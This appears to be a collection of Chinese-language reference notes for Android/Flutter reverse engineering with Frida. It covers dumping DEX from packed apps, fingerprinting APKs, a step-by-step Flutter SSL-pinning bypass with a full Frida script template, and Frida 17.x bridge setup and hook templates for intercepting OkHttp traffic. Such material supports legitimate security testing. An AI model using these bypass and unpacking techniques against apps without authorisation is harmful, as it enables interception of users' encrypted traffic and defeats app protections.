    send({type: 'done', size: offset});
}
"""
# 5. 收集 dump 数据并保存
```

**关键点**：`Process.enumerateModules()` 在 jiagu 下正常工作（纯 Native），但 `Process.enumerateRanges()` 可能因范围太大导致脚本加载超时。优先用模块枚举。

### DEX magic 识别

| Magic | 含义 |
|-------|------|
| `64 65 78 0a 30 33 35 00` | DEX 035 (Android ≤12) |
| `64 65 78 0a 30 33 37 00` | DEX 037 (Android 13+) |
| `6f 61 74 0a` | OAT (包含嵌入式 DEX) |
| `64 65 79 0a` | DEY (优化 DEX) |

读取 DEX file_size：偏移 32 处 4 字节小端序。

## frida 17.x 注意事项

- **frida CLI**：可直接加载 JS 脚本（策略 1/2 的 Native 代码不需要 Java bridge）
- **Python SDK**：
  - 策略 1/2（纯 Native）：可用纯 JS 字符串 `session.create_script(js)`
  - 策略 3（Java Bridge）：需用 `frida.Compiler` 编译 TypeScript（详见 `frida-17x-bridge.md`）
- 使用 `scripts/dex_dump.py` 自动化 dump

<!-- from fingerprint.md -->
# APK Fingerprint 参考

本文件是参考，读完自行判断，不强制执行。

## 目的

判断 APK 的 framework / HTTP stack / 混淆强度，决定下一步走 Java 反编译还是换框架专用工具。

## 判断信号

| 信号 | 结论 | 下一步 |
|---|---|---|
| libflutter.so / libapp.so | Flutter | 换 Flutter 工具，不硬跑 jadx |
| libhermes.so + index.android.bundle | React Native | 换 RN 工具 |
| classes.dex + Retrofit/OkHttp 注解 | 业务 Java/Kotlin | jadx 反编译 + API 抽取 |
| 高熵 + 无 strings | 加固/壳 | 先脱壳再分析 |

<!-- from flutter-ssl-bypass.md -->
# Flutter 应用 SSL Pinning Bypass 方法论

> Flutter 应用的 SSL pinning 在 native 层实现（libflutter.so），不经过 Java TLS。本文档描述完整的定位和绕过流程。
> 适用于：Flutter 编译的 Android/iOS 应用，需要拦截 HTTPS 流量时。

---

## 1. 架构确认（第一步必做）

Flutter 应用可能包含多个架构的 libflutter.so。**必须先确认设备实际运行的架构**，否则所有分析作废。

```bash
# 方法 1：直接查设备（推荐）
adb shell uname -m
# 输出 aarch64 → arm64-v8a
# 输出 x86_64 → x86_64

# 方法 2：查系统属性
adb shell getprop ro.product.cpu.abi
```

**常见错误**：模拟器显示 `x86_64` 但实际运行 `aarch64`（ARM 翻译层）。以 `uname -m` 为准。

确认架构后，从设备拉取实际运行的 libflutter.so：

```bash
# 找到应用的数据目录
adb shell pm path com.target.app
# package:/data/app/~~xxx/com.target.app-xxx/base.apk

# 拉取对应架构的 libflutter.so
adb pull /data/app/~~xxx/com.target.app-xxx/lib/arm64/libflutter.so ./
```

---

## 2. 定位 TrustBuiltinRoots 函数

Flutter SSL pinning 的核心是 `TrustBuiltinRoots` 函数，它在 libflutter.so 的 Dart VM 中。该函数接收 `SSLFilter` 的 native peer 指针，负责将系统 CA 证书加载到 SSL 上下文。

### 2.1 字符串搜索

在 IDA 中搜索字符串 `TrustBuiltinRoots`：

```python
# IDAPython：搜索 TrustBuiltinRoots 字符串
import idautils
import idc

for s in idautils.Strings():
    if "TrustBuiltinRoots" in str(s):
        addr = s.ea
        print("Found at 0x%X: %s" % (addr, str(s)))
```

如果字符串存在，通过交叉引用定位到函数。

### 2.2 ADRP+ADD 引用定位（无符号 libflutter.so）

Flutter Engine 通常是无符号的（剥离了符号表），字符串通过 arm64 的 ADRP+ADD 指令对引用。需要用 IDAPython 脚本搜索：

```python
# IDAPython：ADRP+ADD 字符串引用搜索
# 详见 arm64-reverse-methodology.md
import idautils
import idc
import ida_bytes

target_str = "TrustBuiltinRoots"
results = []

for seg in idautils.Segments():
    seg_start = idc.get_segm_start(seg)
    seg_end = idc.get_segm_end(seg)
    seg_name = idc.get_segm_name(seg)
    
    # 在 .rodata 中搜索字符串
    if '.rodata' in seg_name or '.data' in seg_name:
        ea = seg_start
        while ea < seg_end:
            s = idc.get_strlit_contents(ea)
            if s and target_str in s.decode('utf-8', errors='ignore'):
                print("[+] String '%s' at 0x%X" % (target_str, ea))
                # 查找交叉引用
                for xref in idautils.XrefsTo(ea):
                    func = idc.get_func_name(xref.frm)
                    print("    Referenced from 0x%X (func: %s)" % (xref.frm, func))
                    results.append((ea, xref.frm, func))
                break
            ea = idc.next_head(ea, seg_end)

if not results:
    print("[-] String not found, trying manual search with Search > Text")
```

### 2.3 反编译确认

找到引用字符串的函数后，反编译确认特征：

- 函数接收一个指针参数（native peer）
- 通过 `peer + 偏移` 访问 X509_STORE
- 调用 `X509_STORE_add_cert` / `X509_STORE_set_default_paths` 等 OpenSSL API

---

## 3. 调用策略：借鸡生蛋

`TrustBuiltinRoots` 本身不是导出函数，无法直接通过地址调用。需要找到调用它的上下文。

### 3.1 定位 native peer 提取器

搜索 `SSLFilter` 相关函数，找到从 Dart 对象提取 native peer 的函数。通常特征：

```c
// 典型的 native peer 提取器
void* sub_XXXXX(void* dart_obj) {
    return *(void**)(dart_obj + 16);  // peer 在 offset 16
}
```

### 3.2 Hook 策略

Hook native peer 提取器，在其 `onEnter` 中获取 peer 指针，然后用 `NativeFunction` 调用 `TrustBuiltinRoots`：

```javascript
// Frida: 借鸡生蛋调用 TrustBuiltinRoots（纯 native，不需要 Java.perform）
var libflutter = Process.getModuleByName("libflutter.so");

// TrustBuiltinRoots 地址（从 IDA 确认）
var TrustBuiltinRoots = new NativeFunction(
    libflutter.base.add(0xXXXXXX),  // 替换为实际偏移
    'pointer',
    ['pointer']
);

// Hook native peer 提取器（sub_XXXXX）
var peerExtractor = libflutter.base.add(0xYYYYYY);  // 替换为实际偏移
Interceptor.attach(peerExtractor, {
    onEnter: function(args) {
        // args[0] 就是 native peer
        var peer = args[0];
        
        // 调用 TrustBuiltinRoots(peer) 重新加载系统 CA
        try {
            TrustBuiltinRoots(peer);
            console.log("[+] TrustBuiltinRoots called with peer: " + peer);
        } catch (e) {
            console.log("[-] TrustBuiltinRoots failed: " + e);
        }
    }
});
```

### 3.3 X509_STORE 内存布局

`TrustBuiltinRoots` 内部访问 X509_STORE 的路径：

```
peer (native peer 指针)
  └─ *(peer + 16) = SSL 对象指针
       └─ *(SSL对象 + 104) = X509_STORE 指针
```

验证公式（在 Frida 中）：

```javascript
// 验证 X509_STORE 路径
var peer = args[0];
var sslObj = peer.add(16).readPointer();
var store = sslObj.add(104).readPointer();
console.log("[*] X509_STORE at: " + store);
```

---

## 4. spawn vs attach 策略

### 4.1 为什么 Flutter 必须用 spawn

Flutter 应用的 SSL 初始化在启动阶段（`Dart_Initialize` → 创建 `SSLFilter`）。如果用 attach 模式：

- SSL 已经初始化完成，`TrustBuiltinRoots` 已经执行过
- Hook 来不及生效，SSL pinning 已经在起作用
- Root 检测也在启动阶段执行，attach 时应用已经退出

### 4.2 spawn 模式用法

```bash
# Frida CLI spawn 模式
frida -U -f com.target.app -l bypass.js --no-pause

# Python SDK spawn 模式
import frida
device = frida.get_usb_device()
pid = device.spawn(["com.target.app"])
session = device.attach(pid)
script = session.create_script(open("bypass.js").read())
script.load()
device.resume(pid)
```

### 4.3 spawn 失败排查

spawn 模式偶尔失败（`Failed to spawn: unable to connect to remote frida-server`）：

| 现象 | 原因 | 解决 |
|------|------|------|
| `unable to connect` | frida-server 未运行或端口不通 | 重启 frida-server |
| `unable to connect` | adb 连接不稳定 | `adb kill-server && adb start-server` |
| `process crashed` | 应用检测到 Frida | 反检测措施见 `mobile-frida.md` |
| 间歇性失败 | 设备性能不足或 frida-server 竞争 | 重试 2-3 次；如果持续失败，改 attach + 手动先 kill 再 attach |

---

## 5. 常见失败模式

### 5.1 证书过期

SSL bypass 成功但应用仍拒绝连接。检查代理工具使用的 CA 证书：

```bash
# 查看证书有效期
openssl x509 -in ca.crt -noout -dates
# 如果 notAfter 已过期，需要重新生成

# 常见问题：Let's Encrypt R11 vs R13 交叉签名链
# 旧证书可能使用已过期的 R11 中间 CA
# 解决：更新代理工具的证书，或使用最新的根证书
```

### 5.2 libflutter.so 版本差异

不同 Flutter 版本的 libflutter.so 偏移不同。**必须用设备上实际运行的 libflutter.so 分析**，不能用其他版本。

```bash
# 确认 libflutter.so 的版本
adb shell md5sum /data/app/*/com.target.app-*/lib/arm64/libflutter.so
# 与本地分析版本对比
md5sum ./libflutter.so
```

### 5.3 Flutter 编译模式

| 编译模式 | 特征 | 影响 |
|---------|------|------|
| Debug | 包含调试符号、Dart VM Service | 容易分析和 Hook |
| Profile | 部分优化 | 中等难度 |
| Release | 完全优化、符号剥离 | 需要字符串+ADRP 定位 |

Release 模式下 `TrustBuiltinRoots` 字符串可能被优化掉。替代方案：
1. 搜索 `X509_STORE_add_cert` 导入，反向定位调用者
2. 搜索 `SSL_CTX_set_verify` 调用链
3. 直接 Hook OpenSSL 层（`SSL_CTX_set_verify` 设为 NULL）

---

## 6. 完整 Bypass 脚本模板

```javascript
// flutter_ssl_bypass.js — Flutter SSL Pinning Bypass
// 使用方式: frida -U -f com.target.app -l flutter_ssl_bypass.js --no-pause
//
// 注意: TrustBuiltinRoots 是 native 函数，Interceptor 是 native API，
//       不需要 Java.perform（纯 native 操作）
//
// 使用前必须修改:
//   TRUST_BUILTIN_ROOTS_OFFSET — TrustBuiltinRoots 偏移（从 IDA 确认）
//   PEER_EXTRACTOR_OFFSET — native peer 提取器偏移（从 IDA 确认）

// 以下偏移量必须从目标 Flutter 应用的 IDA 数据库中确认
// 搜索 "TrustBuiltinRoots" 和 "peer_extract" 等字符串定位函数地址
var TRUST_BUILTIN_ROOTS_OFFSET = 0x0;  // 替换为 IDA 中的实际偏移（如 0x3A2B10）
var PEER_EXTRACTOR_OFFSET = 0x0;        // 替换为 IDA 中的实际偏移（如 0x3C4D20）

var libflutter = Process.getModuleByName("libflutter.so");
console.log("[*] libflutter base: " + libflutter.base);

var TrustBuiltinRoots = new NativeFunction(
    libflutter.base.add(TRUST_BUILTIN_ROOTS_OFFSET),
    'pointer',
    ['pointer']
);

Interceptor.attach(libflutter.base.add(PEER_EXTRACTOR_OFFSET), {
    onEnter: function(args) {
        var peer = args[0];
        console.log("[*] Captured native peer: " + peer);
        try {
            TrustBuiltinRoots(peer);
            console.log("[+] TrustBuiltinRoots called — system CA loaded");
        } catch (e) {
            console.log("[-] Error: " + e);
        }
    }
});

console.log("[+] Flutter SSL bypass script loaded");
```

<!-- from frida-17x-api.md -->
# Frida 17.x API 变化速查（移动端补充）

> **通用 API 变化（Module/Memory/Process/Bridge 概述）已沉淀到通用知识库，请先读取:**
>
> `Read frida-17x-api.md`
>
> 本文件仅包含移动端特有的补充说明。

| 当...时 | 使用本节 |
|---------|---------|
| 编写 Frida 脚本遇到 API 不兼容 | §1 通用 API 变化 |
| 在移动端使用 Java Bridge | §2 Java Bridge 变化 |
| 在移动端使用 ObjC Bridge | §3 ObjC Bridge 变化 |
| 需要 16.x → 17.x 迁移 | §4 迁移检查清单 |

---

## 移动端特有说明

### 1. Java Bridge 编译方案（移动端最常用）

Android Hook 需要使用 Java Bridge。Python SDK 中完整编译方案见 `frida-17x-bridge.md`。

核心要点：
- Python SDK `session.create_script("Java.perform(...)")` ❌ 不可用（Java 为 undefined）
- 必须用 `frida.Compiler` 编译 TypeScript（`import Java from "frida-java-bridge"`）
- frida CLI 中 Java bridge 内置，可直接用

### 2. ObjC Bridge 编译方案（iOS）

iOS Hook 需要使用 ObjC Bridge：
- `import ObjC from "frida-objc-bridge"`
- 其余流程与 Java Bridge 相同（frida.Compiler 编译）

### 3. 移动端常见 Module 操作

```javascript
// 获取 libnative.so 的导出（Android）
var mod = Process.getModuleByName("libnative-lib.so");
var funcAddr = mod.getExportByName("target_func");

// 延迟加载场景（SO 可能尚未加载）
var mod = Process.findModuleByName("libnative-lib.so");
if (!mod) {
    // 等待 SO 加载后再 hook
}
```

<!-- from frida-17x-bridge.md -->
# Frida 17.x Bridge 编译与使用指南（移动端）

> Frida 17.0.0 起，Java/ObjC/Swift Bridge 不再内置到 GumJS 运行时。
> **通用 API 变化速查**见 `frida-17x-api.md`。
> 本文档专注于移动端（Android Java / iOS ObjC）的 Bridge 编译和使用细节。

| 当...时 | 使用本节 |
|---------|---------|
| 需要使用 Java Bridge | §1 Android Java Bridge |
| 需要使用 ObjC Bridge | §2 iOS ObjC Bridge |
| Bridge 编译失败 | §3 编译问题排查 |
| 需要选择 Bridge 方案 | §4 方案选择指南 |

---

## 变化背景

**Frida 17.0.0 重大变化**：Java/ObjC/Swift Bridge 不再捆绑在 GumJS runtime 中。

| Bridge | npm 包名 |
|--------|---------|
| Java Bridge | `frida-java-bridge` |
| ObjC Bridge | `frida-objc-bridge` |
| Swift Bridge | `frida-swift-bridge` |

这意味着：使用 `session.create_script(source)` 注入纯 JS 字符串时，全局对象 `Java`、`ObjC`、`Swift` **不存在**（`typeof Java === "undefined"`）。

---

## 方案一：frida CLI（最简单）

直接使用 `frida` 命令行加载 JS 脚本，无需任何额外步骤：

```bash
# Java Hook — REPL 内置 Java bridge，直接用
```

```javascript
// hook.js — Java bridge 自动可用
Java.perform(function() {
    var cls = Java.use("com.example.TargetClass");
    cls.targetMethod.implementation = function() {
        console.log("[*] hooked!");
        return this.targetMethod.apply(this, arguments);
    };
});
```

---

## 方案二：Python SDK + Compiler（推荐用于自动化）

### 前置条件

1. 项目目录需要有 `package.json` + `node_modules/frida-java-bridge`
2. 使用 TypeScript 脚本（`.ts`），显式 import bridge

### 项目初始化（首次）

```bash
mkdir -p /tmp/frida-project && cd /tmp/frida-project
npm init -y
npm install frida-java-bridge
# 如需 ObjC Bridge: npm install frida-objc-bridge
```

### TypeScript 脚本（显式 import）

```typescript
// hook.ts
import Java from "frida-java-bridge";

console.log("Java available:", Java.available);

if (Java.available) {
    Java.perform(function() {
        console.log("Java.androidVersion:", Java.androidVersion);
        
        var cls = Java.use("com.example.TargetClass");
        cls.targetMethod.implementation = function() {
            console.log("[*] hooked!");
            return this.targetMethod.apply(this, arguments);
        };
    });
}
```

### Python 调用代码

```python
import frida
import sys

def on_diagnostics(diag):
    print("[DIAG]", diag, file=sys.stderr)

def on_message(message, data):
    if message["type"] == "send":
        print(f"[SEND] {message['payload']}")
    elif message["type"] == "error":
        print(f"[ERROR] {message['description']}")
    else:
        print(f"[MSG] {message}")

# 1. 编译 TypeScript（显式 import bridge）
compiler = frida.Compiler()
compiler.on("diagnostics", on_diagnostics)
bundle = compiler.build("hook.ts", project_root="/tmp/frida-project")
# bundle 约 750KB（含 frida-java-bridge 运行时）

# 2. 连接设备
pid = device.get_process("com.target.app").pid
session = device.attach(pid)

# 3. 用编译产物创建脚本
script = session.create_script(bundle)
script.on("message", on_message)

# 4. 加载
script.load()
print("Script loaded!")
```

### 关键参数

| 参数 | 说明 |
|------|------|
| `project_root` | 必须是包含 `node_modules/frida-java-bridge` 的目录 |
| `bundle` | 编译产物（约 750KB），直接传给 `session.create_script()` |
| 编译产物内容 | 包含 TypeScript 编译结果 + frida-java-bridge 运行时 + source map |

---

## 方案三：Python SDK + Compiler + ObjC Bridge

```typescript
// hook_ios.ts
import ObjC from "frida-objc-bridge";

console.log("ObjC available:", ObjC.available);

if (ObjC.available) {
    var hook = ObjC.classes.UIViewController["- viewDidLoad"];
    Interceptor.attach(hook.implementation, {
        onEnter: function(args) {
            console.log("[*] viewDidLoad called");
        }
    });
}
```

```bash
npm install frida-objc-bridge
```

Python 代码与方案二相同，只改 `.ts` 文件和 npm 包。

---

## 方案四：Python SDK 纯 Native Hook（无需 Bridge）

如果只需要 Native Hook（Interceptor），不需要 Java/ObjC Bridge：

```python
import frida

session = device.attach(pid)

# 纯 JS 字符串，不需要 Compiler
js_code = """
var mod = Process.getModuleByName('libnative.so');
var funcAddr = mod.getExportByName('target_func');

Interceptor.attach(funcAddr, {
    onEnter: function(args) {
        console.log("[*] target_func called, arg0=" + args[0]);
    },
    onLeave: function(retval) {
        console.log("[*] return=" + retval);
    }
});
"""

# 直接用纯 JS 字符串即可
script = session.create_script(js_code)
script.on("message", lambda msg, data: print(msg))
script.load()
```

---

## 自动化脚本中的 Bridge 项目管理

对于需要 Java Bridge 的自动化脚本（如 DEX dump），推荐：

```python
import os
import subprocess
import tempfile

FRIDA_PROJECT_DIR = os.path.join(tempfile.gettempdir(), "frida-bridge-project")

def ensure_bridge_project():
    """确保 frida-bridge 项目目录存在且有 frida-java-bridge"""
    if not os.path.isdir(FRIDA_PROJECT_DIR):
        os.makedirs(FRIDA_PROJECT_DIR, exist_ok=True)
    
    package_json = os.path.join(FRIDA_PROJECT_DIR, "package.json")
    if not os.path.isfile(package_json):
        with open(package_json, 'w') as f:
            f.write('{"name": "frida-bridge", "version": "1.0.0"}')
    
    node_modules = os.path.join(FRIDA_PROJECT_DIR, "node_modules")
    if not os.path.isdir(os.path.join(node_modules, "frida-java-bridge")):
        subprocess.run(
            ["npm", "install", "frida-java-bridge"],
            cwd=FRIDA_PROJECT_DIR,
            capture_output=True,
            check=True
        )

def compile_java_hook(ts_source_code, ts_filename="hook.ts"):
    """编译包含 Java bridge 的 TypeScript 脚本"""
    ensure_bridge_project()
    
    ts_path = os.path.join(FRIDA_PROJECT_DIR, ts_filename)
    with open(ts_path, 'w') as f:
        f.write(ts_source_code)
    
    compiler = frida.Compiler()
    return compiler.build(ts_filename, project_root=FRIDA_PROJECT_DIR)
```

---

## 错误排查

| 错误 | 原因 | 解决方案 |
|------|------|---------|
| `TypeError: Cannot read property 'perform' of undefined` | `Java` 为 `undefined`，使用了纯 JS 字符串 | 改用 `frida.Compiler` 编译 TypeScript |
| `Error: Cannot find module 'frida-java-bridge'` | 项目目录缺少 npm 包 | 在 `project_root` 目录执行 `npm install frida-java-bridge` |
| 编译后 `Java.available` 仍为 `false` | 目标进程无 Java VM（纯 native 进程） | 换用 attach 到含 Java VM 的进程 |
| `bundle` 过大（> 1MB） | source map 未压缩 | 使用 `frida_compile` 的压缩选项 |
| `npm install` 失败 | 无 Node.js 环境 | 安装 Node.js（`brew install node`） |

---

## 超时排查 SOP

### 症状

- CLI: `Failed to load script: timeout was reached`
- Python SDK: `frida.TransportError: timeout was reached`（在 `create_script()` 时）
- 任何脚本（包括几十字节的纯 Native 脚本）都无法加载

### 根因

frida-server 进程进入异常状态（残留 agent 未清理、进程僵死等），导致后续所有脚本注入超时。

### 排查流程（严格按顺序执行）

```
1. 确认症状：尝试加载一个最小纯 Native 脚本
   Python: session.create_script('console.log("ping"); rpc.exports={ping:function(){return 42;}};')
   CLI: echo 'console.log("ping");' > /tmp/ping.js && frida -U -p <PID> -l /tmp/ping.js

2. 最小脚本也超时 → frida-server 异常 → 重启 frida-server
   adb shell "kill -9 $(adb shell 'ps -A | grep <frida_server_name> | awk \"{print \\$2}\"')"
   sleep 2
   adb shell "nohup /data/local/tmp/<frida_server_path> -D &"
   sleep 3
   确认: adb shell "ps -A | grep <frida_server_name>"

3. 重启后系统性重试所有方案（按优先级）：
   a. CLI + Java bridge（最简单，优先试）→ frida -U -p <PID> -l hook.js
   b. Python SDK 纯 Native → session.create_script(small_js)
   c. Python SDK + Compiler（仅在 a/b 都不需要时）

   ⚠️ 关键：重启 server 后必须重新尝试所有方案，不能只试一个就放弃！
   之前的教训：重启后只测了 Python SDK 纯 Native（成功），没有重新试 CLI + Java bridge，
   误判为"Java bridge 在模拟器上不可用"。实际上重启后 CLI + Java bridge 完全正常。

4. 如果重启后 CLI + Java bridge 仍超时：
   - 检查 frida client 和 server 版本是否匹配（frida --version vs 下载的 server 版本）
   - 尝试 kill 目标 app 后重新启动再 attach
   - 尝试 spawn 模式：frida -U -f com.target.app -l hook.js
```

### 超时 vs 脚本错误区分

| 现象 | 类型 | 处理 |
|------|------|------|
| `timeout was reached`（加载阶段） | frida-server 异常 | 按 SOP 重启 server |
| `Error: Java is not defined`（运行阶段） | 脚本问题 | 用 Compiler 或改用 CLI |
| 脚本加载成功但运行时报错 | 业务逻辑问题 | 检查脚本内容 |
| Python SDK 大 bundle（>500KB）超时 | 传输速度问题 | 优先改用 CLI |

<!-- from frida-hook-principles.md -->
# Frida Hook 核心原则与 Java Bridge 陷阱

> 编写任何 Frida Hook 前必须掌握的 4 条铁律 + Java Bridge 6 个陷阱 + 通用检查清单。适配 frida 17.x。

| 当...时 | 使用本节 |
|---------|---------|
| 编写任何 Frida Hook 脚本前 | §1 4 条铁律 |
| 使用 Java Bridge 时 | §2 Java Bridge 陷阱 |
| Hook 失败需要排查 | §3 通用检查清单 |
| 从 frida 16.x 迁移到 17.x | §4 迁移指南 |

## 4 条铁律

### 铁律 1：不破坏被 Hook 对象的状态

**永远不要在 Hook 中消耗一次性资源。**

```
ResponseBody 是一次性流（one-shot stream）
  ├── body.string()   → 消耗 buffer，之后不可再读
  ├── body.bytes()    → 同上
  ├── body.byteStream() → 同上
  └── response.peekBody() → 看似安全，某些 OkHttp 版本会 SIGSEGV
```

**正确策略：被动拦截** — 不主动去读，hook 消费端，等 app 自己调用时拦截返回值：

```
❌ hook RealCall.execute → 主动调用 body.string() 打印 → 崩溃
✅ hook RealCall.execute → 只打印 request/response headers（不碰 body）
✅ hook ResponseBody.string() → 等 app 自己调用时拦截返回值打印
```

**RequestBody 可以用 okio.Buffer 安全读取**（`writeTo()` 是复制操作不消耗原始 body），但只在打印时读一次，不在循环/链式调用中反复读取。

**判断标准**：
- 该方法是否修改对象状态？→ 不能主动调用
- 该方法是否消耗底层资源（流/buffer/连接）？→ 不能主动调用
- 该方法是否是纯读取/复制？→ 可以

### 铁律 2：数据立即提取为纯 JS 值，不存 Java Wrapper

Frida 的 Java wrapper 是 JNI 引用，随时可能被 GC 回收。

```javascript
// ❌ 存了 Java wrapper，延迟使用时已被 GC
var savedRequest = request;
setTimeout(function() { savedRequest.url(); }, 100);  // "Wrapper is disposed"

// ✅ 立即用 "" + 强制转为 JS 原生值
var url = "" + request.url().toString();
var method = "" + request.method();
var headers = {};
var names = request.headers().names();
var it = names.iterator();
while (it.hasNext()) {
    var name = "" + it.next();
    headers[name] = "" + request.headers().get(name);
}
```

**规则：任何从 Java 对象取的值，在存入变量/对象/数组时，立刻 `"" +` 转为 JS 原生值。**

### 铁律 3：Hook 中的打印必须在原始调用之前

```javascript
// ❌ 打印在 this.proceed() 之后 — 如果 proceed() 抛异常，打印执行不到
overload.implementation = function(request) {
    var info = extract(request);
    var resp = this.proceed(request);
    printInfo(info);  // 可能执行不到
    return resp;
};

// ✅ 打印在原始调用之前 — 确保即使异常也不丢失
overload.implementation = function(request) {
    var info = extract(request);
    printInfo(info);
    var resp = this.proceed(request);
    return resp;
};
```

### 铁律 4：统一日志函数，禁止 console.log("")

```javascript
function tsLog(msg) {
    var d = new Date();
    var ts = d.getHours() + ":" +
        ("0" + d.getMinutes()).slice(-2) + ":" +
        ("0" + d.getSeconds()).slice(-2) + "." +
        ("00" + d.getMilliseconds()).slice(-3);
    console.log("[" + ts + "] " + msg);
}
```

**禁止** `console.log("")` — Frida 中空字符串 log 可能静默失败，吞掉后续输出。

---

## Java Bridge 6 个陷阱

### 陷阱 1：Java 方法包装器不是普通 JS Function

```javascript
// ❌ 不支持
this.someMethod.call(null, arg);
this.someMethod.apply(this, args);
this.someMethod.bind(this);

// ✅ 正确调用
this.someMethod(arg1, arg2);
var result = this.someMethod(arguments[0], arguments[1]);
```

### 陷阱 2：字符串类型混淆

```javascript
// ❌ 不确定类型时直接操作
str.length()   // Java String 方法？还是 JS 报错？
str.length     // JS 属性？还是 Java field？

// ✅ 先转为 JS string
var str = "" + someJavaObj.toString();
var len = str.length;  // JS 属性，100% 安全
```

### 陷阱 3：for 循环中的闭包变量捕获

```javascript
// ❌ 所有回调共享同一个变量
for (var i = 0; i < exports.length; i++) {
    var exp = exports[i];
    Interceptor.attach(exp.address, {
        onEnter: function() { console.log(exp.name); }  // 永远是最后一个！
    });
}

// ✅ 用 IIFE 捕获当前值
for (var i = 0; i < exports.length; i++) {
    (function(exportName, exportAddr) {
        Interceptor.attach(exportAddr, {
            onEnter: function() { console.log(exportName); }
        });
    })(exports[i].name, exports[i].address);
}
```

必须在以下场景使用 IIFE：
- 遍历 `method.overloads` 数组
- 遍历 `module.enumerateExports()` 结果
- 任何循环中创建 `Interceptor.attach` 或 `Java.use` 回调

### 陷阱 4：Java Wrapper 的 GC 问题

```javascript
// ❌ 存了 Java wrapper，延迟使用时已被 GC
var savedObj = someJavaObj;
setTimeout(function() { savedObj.method(); }, 100);  // "Wrapper is disposed"

// ✅ 立即提取为纯 JS 值
var info = { url: "" + request.url().toString() };
```

**Java wrapper 不能跨调用栈帧存储。如果需要在后续使用，必须在当前帧立即提取为纯 JS 值。**

### 陷阱 5：Callback 包装类的 GC 问题

```javascript
// ❌ callback 会被 GC 回收
overload.implementation = function(callback) {
    var wrapped = new WrappedCallback(callback);
    this.enqueue(wrapped);
};

// ✅ 用 Java.retain() 阻止 GC
overload.implementation = function(callback) {
    var origCb = Java.retain(callback);
    this.enqueue(origCb);
};
```

### 陷阱 6：registerClass 类名必须唯一

```javascript
// ❌ 重复注册同名类会报错
var Wrapped = Java.registerClass({ name: "com.hook.MyCallback", ... });

// ✅ 用计数器保证唯一
var counter = 0;
var Wrapped = Java.registerClass({ name: "com.hook.MyCb" + (++counter), ... });
```

---

## frida 17.x Bridge 使用规则

> **详见 `frida-17x-bridge.md`**。核心要点：

| 场景 | 方式 |
|------|------|
| frida CLI (`frida -l hook.js`) | 直接用 `Java.perform(...)` — REPL 内置 bridge |
| Python SDK + Java Hook | **必须** 用 `frida.Compiler` 编译 TypeScript（`import Java from "frida-java-bridge"`） |
| Python SDK + 纯 Native Hook | 直接 `session.create_script(js_string)` — 不需要 bridge |

**禁止** 在 Python SDK 中直接 `session.create_script("Java.perform(...)")` — frida 17.x Java bridge 不内置。

---

## 通用 Hook 检查清单

### 数据安全
- [ ] Response body：是否在 hook 中主动调用了消耗方法？改为被动拦截
- [ ] Request body：是否用了 `okio.Buffer` + `writeTo()` + `readUtf8()`？且只在打印时读一次？
- [ ] body 读取次数：是否在循环/链式调用中反复读取 body？改为只读一次

### Java Bridge
- [ ] 字符串操作：对 Java 返回值做 JS 操作前，是否用 `"" + value` 转为 JS string？
- [ ] Wrapper 存储：是否存了 Java wrapper 并在后续使用？改为立即提取纯 JS 值
- [ ] 闭包变量：for 循环中是否用了 IIFE 捕获变量？
- [ ] overloads 遍历：是否遍历了所有重载？
- [ ] Callback GC：enqueue 的 callback 是否用了 `Java.retain()`？
- [ ] registerClass 唯一性：动态注册的类名是否有唯一后缀？

### 代码结构
- [ ] 打印时机：关键信息打印是否在原始方法调用之前？
- [ ] 统一日志：是否用统一的 tsLog 函数？是否有 console.log("")？
- [ ] try-catch：hook 逻辑是否包裹在 try-catch 中？
- [ ] Native hook 位置：是否放在 `Java.perform()` 外面？
- [ ] 延迟加载：SO 库是否做了延迟加载等待？

### 17.x 兼容性
- [ ] Module API：是否使用了 `Module.findExportByName`？替换为 `Process.getModuleByName(mod).getExportByName(name)`
- [ ] Bridge 编译：Python SDK 中使用 Java Hook 时是否走了 `frida.Compiler`？

### 链式调用（拦截器链）特殊检查
- [ ] ThreadLocal 状态：是否用 tid 做线程隔离？
- [ ] 头完整性：是否用头数量增长判断 request 完整性？
- [ ] 状态清理：isOuterCall 时是否清理了所有 ThreadLocal 状态？

<!-- from frida-hook-templates.md -->
# Frida Hook 架构与模板

> Hook 架构模式、标准 Hook 模板、拦截器链 Hook 模式、Native Hook 要点。适配 frida 17.x。

---

## 项目内置 Hook 脚本

> 项目内置了一系列现成的 Frida hook 脚本，分析常见框架时可直接加载，无需手写。

### 加载方式

```bash
frida -H 127.0.0.1:$HOST_PORT -n <package_name> -l "scripts/hooks/<script_name>"
```

### 内置脚本清单

| 脚本 | 用途 |
|------|------|
| `okhttp3-hook.js` | OkHttp3 请求/响应拦截（headers + body）、拦截器链追踪、WebSocket 监控 |

> 本页后续模板是上述脚本的拆解说明，方便按需定制。

---

## 主动拦截 vs 被动拦截

| 场景 | 模式 | 说明 |
|------|------|------|
| Request headers | 主动拦截 | headers 是纯数据，无 side effect |
| Request body | 主动拦截 | 用 okio.Buffer 复制读取，但只在最终打印时读一次 |
| Response headers | 主动拦截 | 同 request headers |
| Response body | **被动拦截** | hook ResponseBody.string()/bytes()，不主动消耗 |
| Native 函数参数/返回值 | 被动拦截 | Interceptor.attach 的 onEnter/onLeave |

---

## 标准 Hook 模板

```javascript
// 统一日志函数
function tsLog(msg) {
    var d = new Date();
    var ts = d.getHours() + ":" +
        ("0" + d.getMinutes()).slice(-2) + ":" +
        ("0" + d.getSeconds()).slice(-2) + "." +
        ("00" + d.getMilliseconds()).slice(-3);
    console.log("[" + ts + "] " + msg);
}

// 安全获取 Java 类（不存在时不崩溃）
function tryUse(className) {
    try { return Java.use(className); } catch (e) { return null; }
}

// 数据提取函数：立即转纯 JS，不存 Java wrapper，不读 body
function extractInfo(javaObj) {
    return {
        field1: "" + javaObj.field1(),
        field2: "" + javaObj.field2(),
    };
}

function hookSomething() {
    var cls = tryUse("com.example.TargetClass");
    if (!cls) return;

    var overloads = cls.targetMethod.overloads;
    for (var i = 0; i < overloads.length; i++) {
        (function(overload) {
            overload.implementation = function(arg) {
                // 1. 立即提取数据为纯 JS 值
                var info = extractInfo(arg);

                // 2. 在原始调用前打印（即使原始调用抛异常也不丢失）
                tsLog("field1=" + info.field1 + " field2=" + info.field2);

                // 3. 调用原始方法
                var result = this.targetMethod(arg);

                // 4. 原始调用后打印结果
                try {
                    tsLog("result=" + result);
                } catch (e) {
                    tsLog("[hook error] " + e.message);
                }

                return result;
            };
        })(overloads[i]);
    }
}
```

### 关键点

1. **数据提取在原始调用前完成**，转为纯 JS 值
2. **打印在原始调用前**，确保即使异常也不丢失
3. **所有 Java 值用 `"" +` 转为 JS 原生值**
4. **遍历 overloads 时用 IIFE 捕获变量**
